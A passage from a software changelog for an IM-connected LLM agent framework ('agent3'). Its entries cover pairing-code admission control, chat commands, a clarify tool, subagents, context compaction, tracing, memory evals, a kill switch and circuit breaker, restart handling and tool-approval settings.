  OpenAI-compatible HTTP endpoint (parallel tool calls, parsed args, `usage_metadata`, tool result
  `role=tool`/`tool_call_id`, provider CNY pricing) — no network/paid calls. Full suite green, ruff clean.

## 0.34.0 (2026-12-31)

IM admission control — pairing codes for unknown chats (P0 #4).

- `channels/pairing.py` (new): `PairingStore` on `<output_dir>/paired.json` (mode 0600, atomic write +
  `flock`), `pending_code()` (secrets 8-char `XXXX-XXXX`, TTL 600s / `AGENT3_PAIRING_TTL_SECONDS`, reused per chat,
  capped at 50), `approve()`, `add()`, `revoke()`, `list_paired()`, `list_pending()`; corrupt/unreadable store fails
  closed; `AGENT3_PAIRING_ALLOW` env allow-list (exact `channel:subject` or `*:subject`); group chats never get a
  self-service code; `deny_text()` pairing hints.
- `channels/gateway.py`: `Agent3Processor(pairing=..., pairing_store=...)`; pairing gate is the FIRST check in the
  pre-lock admission hook and at the top of `_handle_message` — an unpaired chat gets only the pairing hint (no command
  handling: `/stop` `/usage` `/model` all blocked, no steering/approval, no turn, no history, message text never
  logged or stored). The allow-list file is read fresh on every message so CLI approve/revoke applies immediately
  without restarting the gateway. `dryrun` simulation channel is exempt.
- `cli/pairing.py` + `agent3 pairing` command: `list [--json]`, `approve <code>`, `add <channel:subject>`, `revoke`;
  `agent3 gateway` now enables pairing by default (`--no-pairing` disables).
- Tests: `tests/test_pairing.py` (6 cases: store lifecycle/permissions/expiry/revoke/fail-closed/env allow-list;
  gateway block + CLI approve immediate unblock + commands blocked; group chat has no code; direct processor path
  blocked; dryrun + `--no-pairing` + corrupt store fail-closed; CLI round-trip JSON). Full suite green, ruff clean.

## 0.33.0 (2026-12-31)

Everyday chat commands in the gateway: ``/new`` ``/model`` ``/usage`` ``/compact`` (P0 #3).

- `channels/chatops.py` (new): `parse_chat_op` + `run_chat_op` for `/new` (`/新会话`), `/model` (`/模型`),
  `/usage` (`/用量`), `/compact` (`/压缩`). Formats usage (model, turns, messages, tokens, cost, Hindsight bank),
  handles `/model <name>` / `/model reset`, `/new` (archive + clear), `/compact` (force fold + clear error
  reasons: empty / too_short / summariser failure). State-changing commands refuse while the session is busy
  (`is_active`) with a `/stop` hint; read-only ones always answer.
- `core/turn_engine.py`: per-session model override (`_session_models`, `model_for`, `set_model` clears the
  cached substrate/agent so the next turn rebuilds); `session_usage`, `reset_session` (archives to
  `messages.archive.jsonl`, clears history/turns/usage, keeps workspace + memory), `compact_session`
  (manual compaction ignoring threshold); `_bare_model_for` keeps zero-arg monkeypatch compatibility;
  turn/ledger/inflight/cost all use the session's active model.
- `channels/gateway.py`: `handle_chatop_inbound` installed in the pre-lock admission hook (control → chatops →
  clarify → approval → steering); direct `_handle_message` path also answers commands without running a turn;
  `_substrate_for` / fallback substrate resolve `engine.model_for(key)`.
- Tests: `tests/test_chatops.py` (6 cases: parse; usage + model switch + busy guard; substrate rebuild with the
  overridden model; /new archives + clears; /compact success / too short / empty / failure leaves history intact;
  gateway pre-lock + stream paths). Full suite green, ruff clean.

## 0.32.3 (2026-12-31)

`clarify` — ask the user one structured question mid-turn (P0 #2), plus the host-path half
of the virtual-path fix.

- **New `core/clarify.py`**: `format_clarify_prompt` / `parse_clarify_reply` /
  `PendingClarify` (pure) and `make_clarify_tool(ask)` → LangChain tool `clarify(question,
  options)`. The tool always exists in the substrate tool list; without a channel it returns
  a notice telling the model to ask in its final reply, a 300s (`AGENT3_CLARIFY_TIMEOUT`)
  silence returns "(no answer within Ns — proceed with your best assumption…)".
- **IM gateway**: `Agent3Processor._make_clarifier` pushes the question and blocks the turn
  thread on a `threading.Event`; `handle_clarify_inbound` resolves the next inbound message
  **pre-lock** (a running turn holds the session lock, so the answer must not queue behind
  it), before approvals and before steering; `_handle_message` has the same branch for tests
  / non-pre-lock paths. `obs` records `clarify` (answered / timeout / no channel).
- **`core/paths.py`**: `normalize_virtual_path(path, workspace)` now also folds an absolute
  *host* workspace path (`<workspace>/answer.txt`, e.g. what `pwd` in the shell shows) back
  onto the virtual root. Found by the clarify probe: the model ran `ls`, saw the host path,
  and wrote `<workspace>/data/agent3/…/workspace/answer.txt` — one very deep level too deep.
- Verified live (real model + real octop `ChannelManager` + FakeChannel): turn calls
  `clarify` → chat receives "❓ 我需要你确认一件事：答案要红色还是蓝色？ 1. 红色 2. 蓝色" →
  reply "蓝色" resolves pre-lock in 1.5s → `answer.txt` written at the workspace root.
- Tests: `tests/test_clarify.py` (6, incl. a real manager round-trip and the timeout path),
  `tests/test_paths.py` +2; suite 592 passed.

## 0.32.2 (2026-12-31)

`sub_agents/<name>/AGENT.md` is finally wired to deepagents `subagents=` (P0 #1 of the
Hermes capability-gap plan).

- **New `core/subagents.py`**: `load_subagents` parses `sub_agents/<dir>/AGENT.md`
  (frontmatter `name`/`description`, body = system prompt; caps 20 agents / 500-char
  description / 8000-char prompt; bad name, missing description, duplicate name, bad YAML and
  unreadable files are skipped with a warning). `build_subagent_specs` appends the specs plus
  an explicit `general-purpose` spec, and gives **every** spec the parent's `middleware` and
  `skills` — deepagents' auto-added general-purpose subagent would otherwise run without the
  agent³ SecurityPolicy / hooks / budget / loop guard, so `task` could bypass approvals.
- **Wired**: `build_agent_with_prompt(..., subagents=)`, `build_agent(...)` defaults to
  `build_subagent_specs(tree_dir)`, and `DeepAgentsSubstrate.subagents=True` loads the
  workspace's custom subagents (a load failure logs a warning and never breaks the turn).
- Verified live: harness with `sub_agents/researcher/AGENT.md` → `agent3 ask "用 task 工具把
  6*7 委派给 researcher 子代理"` → trajectory shows `task … subagent_type='researcher'` and the
  observation ends with the subagent's `SUBAGENT_OK` marker (14,650 tokens, ¥0.0151, 2.7s).
- Tests: `tests/test_subagents.py` (5 tests, incl. a real deepagents graph proving a custom
  subagent runs and inherited middleware is invoked 3× — main → subagent → main); suite 584 passed.

## 0.32.1 (2026-12-31)

Virtual-path alias: `/workspace/x` now means `<workspace>/x`.

- **New `core/paths.py`**: `normalize_virtual_path` / `normalize_file_args` fold the container
  convention `/workspace…` onto the virtual root (`/workspace/answer.txt` → `/answer.txt`,
  `/workspace` → `/`); relative paths, `..`, non-path args and `execute` commands are untouched.
  `make_path_middleware` rewrites file-tool arguments (`file_path` / `path` / `pattern`).
- **Wired innermost** in `DeepAgentsSubstrate.build` (after hooks, so a hook rewrite of a path
  is normalised too) — the middleware stack is now 6 deep in `standard` / 5 with security off.
- Why: on eval task `fy-label` the model wrote `/workspace/answer.txt`, the virtual backend
  faithfully created `<workspace>/workspace/answer.txt`, and the grader (which reads
  `<workspace>/answer.txt`) scored 0 although the answer was right.
- Verified: `agent3 ask "用 write_file 把 hello 写到 /workspace/alias_probe.txt …"` →
  file lands at `workspace/alias_probe.txt`, no nested `workspace/` dir; eval `fy-label`
  with `--memory-bank agent3-memeval-r2` → pass 1/1 (6 llm + 8 tool spans, ¥0.0358).
- Tests: `tests/test_paths.py` (4 tests); suite 579 passed.

## 0.32.0 (2026-12-31)

Compaction actually converges — and its cost is now visible in the trace.

The per-call trace exposed the defect: in a tool-heavy QQ turn (273 messages, 347 k chars)
compaction dropped 135 messages but kept a **202 k-char tail**, still over the 150 k threshold,
so the *next* turn compacted again (another 20 s / ¥0.05 summarisation call) and often again.

- **Tail budget (`AGENT3_COMPACT_TAIL_CHARS`, default 60 000 chars)**: `split_index` now moves
  the cut *forward* until the verbatim tail fits — `split_index` only walks back to a human
  message *if* that tail is within budget, otherwise it cuts inside the tool-call run, skipping
  any orphan `ToolMessage` so the kept window never opens on a dangling tool result.
- **Summary cap (`AGENT3_COMPACT_SUMMARY_CHARS`, default 2 000)**: the prompts now ask for
  ≤1200 chars and `cap_summary()` hard-truncates (preferring a sentence/newline boundary) so the
  summary cannot become the next oversized message.
- **Chunk default 80 000 → 120 000 chars**: two fold calls instead of three for a 200 k-char
  fold.  `info` gained `chunks` / `tail_chars`.
- **Compaction is a trace span**: `_maybe_compact` records `{"kind": "compact", dropped_messages,
  chars_before, chars_after, summary_chars, chunks, tail_chars}`; `trace.summarize` groups model
  calls by `purpose` (`chat` / `compact` / `wrapup`) with cost + latency and reports
  `compact_calls` / `compact_saved_chars`; `format_text` prints the purpose table, the compact
  rows and tags span lines with `[purpose]`.
- **Measured on the real QQ session history** (`runs/agent3-compact-probe`, deepseek-flash):
  347 587 chars / 273 msgs → 4 828 chars / 8 msgs (was 202 297 / 139), 2 chunks, 10.6 s, ¥0.0824,
  summary 1 772 chars — and the result is below the 150 k threshold, so the next turn does not
  compact again.  Provider accepts the assistant-first tail (probe: 1356 prompt tokens → "收到").
- Tests: +6 compaction (tail budget inside a tool-heavy turn, orphan tool skip, converging
  result, summary cap, sentence-boundary cap) +2 trace (purpose roll-up, compact span);
  full suite **575 passed**.

## 0.31.0 (2026-12-31)

Observability layer: a per-call trace (span per model call / tool call).

- **New `infra/trace.py`** — `trace.jsonl` per session: one row per model call and per tool
  call with `duration_ms`, `prompt_tokens`, `completion_tokens`, `cost_cny`, `status`,
  `error` (+ `tools_requested` for model calls, `args_sha` / `result_chars` for tool calls,
  `purpose` for the side calls: `compact`, `wrapup`, `recover_wrapup`).  `record_span`
  scrubs secrets through `guard`, never raises; `span(...)` is a context manager;
  `summarize` rolls up calls, p50/p95 latency, per-tool table, per-model cost, slowest spans.
  Directory resolution: explicit `set_dir` (bench rollouts, `ask`/`chat` runs) → else the
  `obs` session dir bound by the turn engine.
- **New `core/tracing.py`** — `make_trace_middleware`: an `AgentMiddleware` recording a span
  per `wrap_model_call` / `wrap_tool_call`, installed **outermost** in
  `DeepAgentsSubstrate.build` so its latency covers security/budget/progress/steering/
  loop-guard/hooks.  `DeepAgentsSubstrate.model_name` labels the spans.
- **Side calls are traced too**: context compaction (`_invoke_text`), the budget wrap-up call
  (`budget.wrapup_message`) and the recursion-limit recovery call (`TurnEngine._recover_turn`)
  were invisible cost before — now each is a span with its own tokens and cost.
- **Turn span + ledger:** each turn appends a `turn` span and the manifest gained
  `model_calls` (ledger totals / per-session summary and `agent3 trace` show it).
- **`agent3 trace --calls` / `--spans N`**: `--calls` adds the span roll-up (llm/tool counts,
  p50/p95, per-tool table, per-model cost), `--spans N` prints the last N spans one per line
  (`06:22:22 llm deepseek-flash 824ms tok=7185+128 ¥0.0077`); `--json` includes a `trace`
  block.  Spans are collected from `trace.jsonl`, `sessions/*`, `*/` and `executions/**`.
- **Eval / ask / chat:** rollouts bind the trace dir to the run dir and write `llm_calls`,
  `tool_call_spans`, `llm_ms`, `tool_ms` into `meta.json`; `agent3 ask` adds the same four
  to its meta; `agent3 chat` accumulates spans in the session dir.
- Measured: `agent3 ask "…print(6*7)"` → 3 llm + 3 tool spans, 21997+264 tokens, ¥0.0230,
  llm p50 594ms (meta ¥0.0231); eval `fy-label` + `refund-fee` → 13 llm + 15 tool spans,
  ¥0.0779, `memory_save` alone 1589ms (now visible).
- Full suite: 569 passed.

## 0.30.0 (2026-12-31)

Hindsight memory recall contrast on the eval set (`agent3 memory-eval`), plus eval hygiene.

- **New `evals/tasks-memory/` (3 tasks)** whose answer depends on a company rule that is *not*
  in the workspace (fiscal-year definition / refund settlement rule / travel meal allowance) and
  lives only in the memory bank (`_seed/*.md`).
- **New `agent3 memory-eval`**: runs the same tasks twice — `base` (no bank) and `memory`
  (bank seeded from `--seed`, default `<tasks-dir>/_seed`) — and writes `memory-eval.json` with
  per-task pass, tokens, wall time, `memory_recall_calls` and the recalled context preview.
  Measured 2026-12-31, deepseek-flash: **base 0/3 → memory 3/3**; prompt tokens 144,096 → 137,295
  (recall made the agent stop digging), wall 62.0s → 18.1s, ≈¥0.17 vs ¥0.15.
- **`agent3 eval`**: new `--memory-seed FILE|DIR` (retain into `--memory-bank` before the
  rollouts) and `--memory-autosave` (save each answer back, for cross-run learning).
- **Eval rollouts are hermetic by default**: `bench.evals.HERMETIC_TOOLS` turns off
  web / browser / vision / tts / imagegen / A2A / MCP / cognition / world / workflow tools, so a
  benchmark run only gets file tools (+ memory tools when a bank is set) and cannot call other
  agents or the internet. `agent3 eval --full-tools` restores the old surface.
- **Rollout failures no longer abort the suite**: `Agent3EvalAdapter.execute` catches the
  exception, records it as `meta.json:error`, and scores the run 0. Eval runs now pass
  `recursion_limit=64` (was hardwired 32) — the base 5-task set then scores 5/5 again
  (`log-report` had hit `GraphRecursionError` at 32).
- `DeepAgentsSubstrate.run_agent(..., recursion_limit=32)` is now a parameter, and
  `last_memory_context` exposes the recalled text that was injected into the prompt.
- `tools/memory.seed_path(path, bank_id)` retains one memory item per file.
- Regression set re-run with the new defaults: `agent3 eval` 5/5, 417,697 tokens, ¥0.46.

## 0.29.1 (2026-12-31)

Make the `openai` proposer channel real: route `LlmProposer` through harness2's shared path.

- harness2 `Proposer` gains `inprocess_runner` (a `(cwd, mission, system, wall) -> (text, cost,
  err)` callable); `_openai` delegates to it, so caching, retries, audit trail, the concurrency
  semaphore and workspace harvesting all apply to the openai channel exactly as they do for the
  CLI channels. Without a runner it raises, instead of silently falling back to the opencode CLI.
- agent3 `bench/proposer_llm.py`: `LlmProposer.call()` override deleted — the class now only
  sets `inprocess_runner` in `__post_init__`.  Properties gained: response cache
  (`<label>.<fingerprint>.response.md`), retry/attempts (`Proposer.attempts`), audit files
  (mission/system/response/meta) and harvest workspace naming.
- Tests: `tests/test_proposer_llm.py` updated to the `openai` channel; new test asserts the
  audit files, harvest workspace and cache hit (agent is built once, twice-called label cached).

## 0.29.0 (2026-12-31)

Stage-1 prep: a real OpenAI-compatible proposer channel instead of the `claude_cli` placeholder.

- `third_party/harness2` (our fork): `CHANNELS` gains `openai`; `resolve_channel_model` accepts a
  bare model id for it; `PROPOSER_MODEL_BY_CHANNEL["openai"]` exists; `Proposer.call` dispatches
  through an explicit runner table and `_openai` raises loudly ("served in-process by the host's
  own Proposer") instead of silently falling through to the opencode CLI.
- `cli/bench.py`: `agent3 run` now asks for `ChannelSpec("openai", <model>)`.
- Tests: `tests/test_bench_cli.py` asserts the channel spec reaches `LlmProposer`.

## 0.28.2 (2026-12-31)

Gateway fallback honours its own endpoint/credentials.

- `channels/gateway.py` — `_build_substrate(..., base_url=, api_key=)` and
  `_fallback_substrate_for()` now pass `engine.fallback_base_url` / `engine.fallback_api_key`
  (previously the gateway factory dropped them, so a fallback on another provider — or with a
  bad primary key — could never succeed). Empty values still mean "primary credentials".
- Test: `tests/test_recovery.py::test_gateway_fallback_substrate_honours_its_own_credentials`.
- Real-machine probe (gateway processor, bad primary key + real fallback key): reply was
  `🔄 主模型（deepseek-flash）调用失败，本轮由备用模型 deepseek-chat 回答。` + answer,
  `session.json` model = `deepseek-chat`.

## 0.28.1 (2026-12-31)

Fallback-model notice: when the primary model fails and the fallback model answers the turn,
the reply now says so instead of being silent.

- `core/turn_engine.py` — `FALLBACK_NOTICE_TEMPLATE`; the answer is prefixed with
  `🔄 主模型（<primary>）调用失败，本轮由备用模型 <fallback> 回答。` and the same text is
  what lands in `transcript.jsonl` (history stays clean).
- Tests: `tests/test_recovery.py::test_fallback_answer_is_labelled_in_chat_and_transcript`,
  `tests/test_resilience.py` expectation updated.

## 0.27.0 (2026-12-31)

Kill switch: pause / resume + an automatic circuit breaker.

- `core/switch.py` — one shared state file (`$AGENT3_HOME/switch.json`, `AGENT3_SWITCH_FILE`
  overrides, mode 0600): `pause(reason, minutes, by)` / `resume()` / `paused()` / `state()`,
  `describe()` / `status_text()` / `paused_notice()`. A timed pause auto-resumes; a manual one
  needs `/resume`. Corrupt files are ignored (never block a turn).
- Circuit breaker: `note_failure()` / `note_success()` count consecutive failed turns inside a
  window (`AGENT3_BREAKER_FAILURES` default 5, `0` disables; `AGENT3_BREAKER_WINDOW_SECONDS`
  default 1800) and trip the switch itself (`by="breaker"`) so a dead model/key cannot burn
  every message. `TurnEngine._record_failure` feeds the counter, a successful turn clears it.
- Enforcement: gateway `_handle_message` answers "⏸ 已暂停…/resume" without running a turn; the
  cron loop marks due jobs as run but skips firing (no burst after resume); the A2A server
  rejects `SendMessage` with `TASK_STATE_FAILED` + the notice. Boot logs the paused state.
- Chat control commands (`channels/control.py`), handled in the **pre-lock** admission hook
  like `/approve`, so they work while a turn is running: `/pause [分钟] [原因]`, `/resume`,
  `/status`, `/stop` (pause + abort the running turn). Chinese aliases `/暂停 /恢复 /状态 /停止`.
- Cooperative abort: `TurnProgress.request_abort()` + `check_stop()` raise `TurnAborted` at the
  next model/tool boundary; `TurnEngine.abort(key=None)` targets one or every active turn; the
  aborted turn is recorded as `⏹ 已按你的要求中止这一回合…` (`ABORTED_TURN_NOTICE`), not as a
  breaker failure.
- CLI: `agent3 pause [-m MINUTES] [-r REASON]`, `agent3 resume [--status]`; `agent3 doctor`
  gained a `switch` check (paused → warn with the `agent3 resume` hint, or the failure streak).
- Tests: `tests/test_switch.py` (44 cases) + `test_doctor.py` switch check; `tests/conftest.py`
  isolates `AGENT3_SWITCH_FILE` so a paused gateway cannot leak into the suite.

## 0.26.0 (2026-12-31)

`agent3 doctor` — read-only self-diagnosis (Hermes' `doctor` counterpart).

- `cli/doctor.py` + `agent3 doctor [--live] [--json] [--config YAML] [--output DIR] [--self-dir DIR]`:
  version/metadata, repo commit, harness (prompt/skills/hooks.json/plugin syntax), LLM credentials,
  fallback-model config, Hindsight reachability (TCP), cron jobs (overdue detection), gateway state
  (sessions, ledger errors, leftover inflight markers), A2A token/peers, disk, optional deps.
  `--live` adds three bounded real calls: primary model, fallback model, Hindsight recall.
  `--config` loads `<config>.env` first so the report describes the real deployment.
  Exit code 1 only when a check fails (warnings are advisory).
- `infra/config.fallback_model_spec()`: an `AGENT3_FALLBACK_MODEL` that is not the configured
  Hermes `fallback_model` block model is a deliberate override and no longer inherits that block's
  endpoint/credentials (OpenRouter answered 400 "model id is ambiguous" for `deepseek-chat` there);
  empty endpoint/key ⇒ the primary credentials are used.
- Tests: `tests/test_doctor.py` (23 cases).

## 0.25.0 (2026-12-31)

Stability round: crash recovery for turns that die mid-flight, a per-turn watchdog, a
fallback model that can live on another provider, and a gateway env file.

- `infra/store.py`: `write_inflight` / `read_inflight` / `clear_inflight` (`inflight.json`
  write-ahead marker, secrets redacted).
- `core/turn_engine.py`: every turn writes the marker before `invoke` and clears it when the
  turn ends (success or failure); `TurnEngine.recover_interrupted()` turns leftover markers
  into a transcript row (`INTERRUPTED_TURN_NOTICE`) at boot and returns the records;
  `TurnTimeout` is handled with its own `⏱` notice (no fallback, no retry);
  `_record_failure(..., notice=...)`; fallback model now carries its own base_url/api_key.
- `core/progress.py`: `DEFAULT_TURN_TIMEOUT_SECONDS` / `turn_timeout_seconds()`
  (`AGENT3_TURN_TIMEOUT_SECONDS`, default 1800, 0 disables), `TurnTimeout`, `TurnProgress.reset(max_turns, timeout)`
  + `over_deadline` / `check_deadline`; the progress middleware checks the deadline at every
  model-call and tool-call boundary.
- `channels/notices.py`: `INTERRUPTED_TEXT` + `send_interrupted_notices()` (per-session chat notice
  for interrupted turns); `channels/gateway.py`: recovery runs at boot, notices are sent 2s later.
- `infra/config.py`: `fallback_model_spec()` (env → shared Hermes `fallback_model` block, with the
  provider's own credentials), `load_env_file()`, `gateway_env_file()`;
  `core/llm.make_chat_model(model, base_url=…, api_key=…)`;
  `cli/serve.py` loads `<config>.env` (e.g. `agent3-gateway.env`, gitignored) at gateway start.
- Tests: `tests/test_recovery.py` (18 cases); 400 passed, ruff clean.

## 0.24.0 (2026-12-31)

IM interaction feedback parity with Hermes: progress heartbeat, mid-run steering, restart / back-online notices.

- `core/progress.py` (new): `TurnProgress` (thread-safe iteration / max_turns / activity snapshot),
  `format_heartbeat` (`⏳ 正在处理——{N} 分钟，第 {i}/{m} 步，{activity}`), `format_redirect`
  (`↪ 已重定向当前运行（…）。我会根据你的修正进行调整。`), `heartbeat_seconds()` (`AGENT3_HEARTBEAT_SECONDS`,
  default 180, 0 disables); `make_progress_middleware(progress, budget)` records model calls (`starting API call #N`)
  and tool calls (`running: <tool>` / `finished: <tool>`).
- `core/steering.py` (new): `SteeringQueue` (pending / consumed inbox), `make_steering_middleware(queue)` drains the
  queue at each model-call boundary and appends a `HumanMessage` correction via `request.override(messages=...)` —
  the running turn is not killed and existing tool results are kept.
- `core/substrate.py`: new `progress` / `steering` fields; middleware order
  `[security, budget, progress, steering, loopguard, hooks]`.
- `core/turn_engine.py`: per-session progress/steering objects; `is_active` / `steer` / `progress_snapshot`;
  `run_turn` marks the session active and clears pending steering in `finally`; `_continue_with_steering` runs a
  follow-up invoke when a correction arrives after the last model call; consumed corrections are inserted into history.
- `channels/gateway.py`:
  - `_run_turn_with_heartbeat` — runs the turn in a thread and pushes a heartbeat to the IM chat every interval;
  - `handle_steering_inbound` + `handle_pre_lock_inbound` — a message arriving while the session is busy is claimed
    in the pre-lock admission hook (same pattern as approvals), acked with `format_redirect`, and injected;
  - records recent chats; `run_gateway` handles SIGTERM/SIGINT gracefully: sends shutdown notice to recent chats,
    writes the restart marker, stops the channel manager; after boot (2s) sends the back-online notice and clears it.
- `channels/notices.py` (new): recent-chat registry (`lifecycle_chats.json`, 3-day window, max 20), shutdown/online
  broadcast helpers, `restart_pending.json` marker (written only when a goodbye was actually delivered).
- Tests: `tests/test_live_feedback.py` (11 cases: progress format/env/middleware, steering queue/middleware/real
  deepagents graph injection, TurnEngine follow-up + history insert, gateway steering ack, heartbeat during slow turn,
  notice registry/marker/broadcast, substrate middleware wiring). 384 passed, coverage 96.59%, ruff clean.

## 0.23.0 (2026-12-31)

Deferred self-restart — a restart must never kill an in-flight turn (and its reply).

- `infra/restart.py` (new): `request_restart(reason)` only **queues** a restart; `flush_pending_restart()`
  spawns it in a detached unit (`systemd-run --on-active=1.5 --unit=<unit>-restart-<pid>-<ts> --collect
  /bin/systemctl restart <unit>`, fallback `/bin/sh -c "sleep N; systemctl restart <unit>"`).
  Env: `AGENT3_RESTART_UNIT` (default `agent3-gateway`), `AGENT3_RESTART_DELAY` (default 1.5 s),
  `AGENT3_RESTART_DRY=1` (log only). `make_restart_tools()` → `request_restart` tool.
- `channels/gateway.py`: `Agent3Processor.__call__` wraps `_handle_message` in `try/finally`, so the flush
  runs when the channel closes the event stream (`aclose` after `COMPLETED`) — i.e. **after the reply is out**;
  `_extra_tools` exposes `request_restart`; `_run_cron_job` flushes after the cron push.
- `channels/a2a.py`: flush after the JSON-RPC response was written.
- `core/security.py`: `_is_self_restart()` — in `system` mode a shell segment whose leading program is
  `systemctl`/`service`/`systemd-run` and that stops/restarts **this** unit is DENY with a pointer to the
  `request_restart` tool (this blocks tonight's `systemd-run --on-active=25 … restart agent3-gateway` race,
  which swallowed two replies: 03:2x–03:5x serial probes and 04:22 my own). `systemctl status` and arguments
  that merely mention the command keep their previous classification.
- `self/systemprompt.md`: "never restart the gateway from the shell — use `request_restart`".
- Tests: `tests/test_restart.py` 7 项（队列/去重/flush、systemd-run 与 shell 回退命令、delay 解析与 dry-run、
  回复送出后才 spawn 的门控、无请求不 spawn、工具排队、processor 暴露工具）；`tests/test_security.py`
  更新（self-restart deny + 对照组）。全量 443 passed、ruff 全清。

## 0.22.0 (2026-12-31)

Tool whitelist for chat approval — `execute` no longer nags the user.

- `channels/gateway.py`: `Agent3Processor(auto_approve_tools=...)`; the approver callback returns
  `True` for whitelisted tools **before** any chat round-trip, logging `approval auto session=… tool=…`
  and recording an `approval` event with `auto: true`. `DENY` decisions never reach the approver, so
  catastrophic shell commands stay blocked; non-whitelisted tools still ask in chat (fail-closed without a channel).
- `infra/config.py`: `parse_tool_names("execute,process_start")` (comma/space/semicolon, dedup; `off`/`none`/`-`/empty → no whitelist)
  and `DEFAULT_AUTO_APPROVE_TOOLS = "execute,process_start"`.
- `cli/serve.py`: `agent3 gateway --auto-approve-tools` (default: the two shell tools; pass `off` to restore
  chat approval for everything). The library default on `Agent3Processor` stays empty (interactive) — deployment decides.
- `pyproject.toml`: `[tool.pytest.ini_options] testpaths = ["tests", "third_party/harness2/tests"]` + `norecursedirs`
  — a bare `pytest` no longer collects throwaway test copies inside `a2a_runs/` / `gateway_runs/` session workspaces
  (which caused collection errors and silently rewrote `tests/test_cli_cron.py`). 436 passed.
- Tests: `tests/test_approval.py` adds 4 cases (whitelist skips chat + `auto` event, default stays interactive,
  `parse_tool_names` edge cases, `cmd_gateway` passes the flag through).

## 0.21.0 (2026-12-31)

Deterministic staged workflows — the DecisionProcess (KADP) leg of the cognition complement.

- `tools/workflow.py` (new): a session-scoped staged state machine driven by `cognition.DecisionProcess`:
  - `workflow_define(name, stages=[{id, desc?, next?}], start="")` validates ids (regex, unique, ≤40), resolves
    omitted `next` to the linear successor (last stage terminal), rejects unknown/self links, replaces any previous
    workflow and stores `<workspace>/.agent3/workflow.json` (atomic write, file lock).
  - `workflow_advance(to, note="")` runs one DecisionProcess step (`DecisionProcess(factory)` + per-transition
    `Operator`s with `can_perform`/`perform`): only declared next stages are accepted; illegal transitions raise
    `illegal transition <from> -> <to>; allowed next: [...]` with state unchanged; reaching a terminal stage sets
    `done`; history entries `{from,to,note,ts}` capped at 200.
  - `workflow_status()` → `{defined,name,current,current_desc,next:[{id,desc}],done,history:[-10:]}`;
    `workflow_summary(workspace)` → one line for the prompt (`workflow 'deploy': stage 'precheck' (next: apply)`),
    never raises on corrupt files.
  - `make_workflow_tools(workspace)` → `workflow_define` / `workflow_advance` / `workflow_status`;
    missing `cognition` → warning + `[]`.
- `core/substrate.py`: new field `workflow: bool = True`; tools wired after worldgraph; `workflow_summary` appended to
  the `## Session working state (world graph)` prompt block (same ≤400-char world summary + ≤160-char workflow line).
- `self/skills/staged-workflow/SKILL.md` (new): when to declare a workflow vs when `todo_write` suffices; how to read
  the injected stage line; follow `allowed next` after a rejected transition.
- Tests: `tests/test_workflow_tools.py` (6 cases: linear flow/done, branching + illegal skip unchanged, define validation
  + redefine resets, summary + corrupt tolerance, tool invoke + missing-dependency degrade, substrate wiring/injection);
  existing exact tool-list assertions pass `workflow=False`. 362 passed, coverage 97.34%, ruff clean.

## 0.20.1 (2026-12-31)

Fix the world-state concurrency race exposed by the v0.20.0 live probe (parallel tool calls in one model step).

- Root cause: the model emitted two `world_upsert` tool calls in one AI message; deepagents runs them in
  separate threads. Both did read→mutate→write with no lock, and `store.atomic_write_text` used the temp name
  `<file>.tmp<pid>` — the same temp file for both threads. Result: `FileNotFoundError: …world.json.tmp<pid> → …`
  and a truncated/interleaved `world.json` (`corrupt world state file: Extra data`), which caused the model to
  spend 14 tool calls (¥0.172) trying to recover/verify by reading the source and even rewriting `world.json`.
- `tools/worldgraph.py`: per-state-file `threading.RLock` + `fcntl.flock` (`_world_lock`) around read-modify-write
  in `upsert_entity` / `relate` / `clear_world` (serializes parallel tool calls in-thread and cross-process).
- `infra/store.py`: `atomic_write_text` now uses `tempfile.mkstemp` (unique per call, cleaned up on failure)
  instead of the shared `<name>.tmp<pid>` temp path — the same race could hit any concurrent writer of the same file.
- `self/skills/working-memory/SKILL.md`: tells the model parallel `world_*` calls are safe and not to hand-edit
  `world.json` or re-verify tool results by reading source.
- Tests: `tests/test_worldgraph_tools.py` adds 2 cases (12 parallel upserts + 12 parallel relates all land;
  40 parallel `atomic_write_json` to one path leave valid JSON and no temp files). 356 passed, coverage 97.43%.

## 0.20.0 (2026-12-31)

World-state summary injected into the system prompt (compact, capped, opt-out).

- `tools/worldgraph.py`: `world_summary(workspace, max_chars=400)` renders the session working state
  (`entities: A(task) {"step": 1}; B(task)` / `relations: A -depends_on-> B`), truncating with
  `…(+N entities, M relations)`; returns `""` when empty or the state file is corrupt (never breaks a turn).
- `core/substrate.py`: `build_agent(..., world_context=None)` / `build_system_prompt(..., world_context=None)` append a
  `## Session working state (world graph)` block after the Hindsight block (separate section — Hindsight prefetch and its
  768-token budget untouched); `DeepAgentsSubstrate.build()` computes it from the workspace when `worldgraph=True`
  and `AGENT3_WORLD_CONTEXT` is not `0/false/no/off`. Because the agent-rebuild fingerprint covers workspace files,
  world state written during a turn is reflected in the next turn's prompt.
- `self/skills/working-memory/SKILL.md`: documents the injected block; `world_read` is for full details, not a
  mandatory per-turn call.
- Tests: `tests/test_worldgraph_tools.py` adds a 7th case (summary format/truncation/corrupt-tolerance, prompt
  injection presence/absence, substrate wiring + env opt-out + `worldgraph=False`). 354 passed, coverage 97.47%.

## 0.19.0 (2026-12-31)

Per-session typed working state (cognition.WorldGraph) — deliberately NOT long-term memory.

- `tools/worldgraph.py` (new): `make_worldgraph_tools(workspace)` → `world_read` / `world_upsert` / `world_relate` /
  `world_clear`, backed by a real `cognition.WorldGraph`:
  - `WorldNode(Entity)` = `name` + `kind` + `attrs` (a JSON object serialized to a hashable string — dicts break
    WorldGraph snapshots because `Frozen*` needs hashable fields); relations are per-predicate dynamically built
    `BinaryRelation` subclasses (`rel_<predicate>` is the edge key in cognition's MultiDiGraph).
  - state file `<workspace>/.agent3/world.json` (atomic write), reloaded/rebuilt on every tool call, so it survives
    agent rebuilds and is safe to discard; limits 200 entities / 400 relations / 2000 attr chars; predicate regex;
    corrupt file → error (never silently dropped); secrets scrubbed via `guard.scrub_value`.
  - **Hindsight untouched**: `tools/memory.py`, the per-turn `recall_text(..., max_tokens=768)` prefetch and
    `memory_autosave` are unchanged — this is working memory only, per the design rule "session-derived state here,
    durable facts in Hindsight".
  - `cognition` optional dependency missing → warning + empty tool group.
- `core/substrate.py`: `worldgraph: bool = True` field; tools wired after the other groups.
- `self/skills/working-memory/SKILL.md` (new): explicit split table (`world_*` vs `memory_*`), when to write/read
  working state, pairing with `cognition_plan_tasks`, and the never-store-secrets / never-store-long-term-facts rules.
- Tests: `tests/test_worldgraph_tools.py` (6 cases: roundtrip/filter/replace-keeps-relations, validation + corrupt
  file, entity limit, relation limit, tool invoke + missing-dependency degrade, substrate include/disable); existing
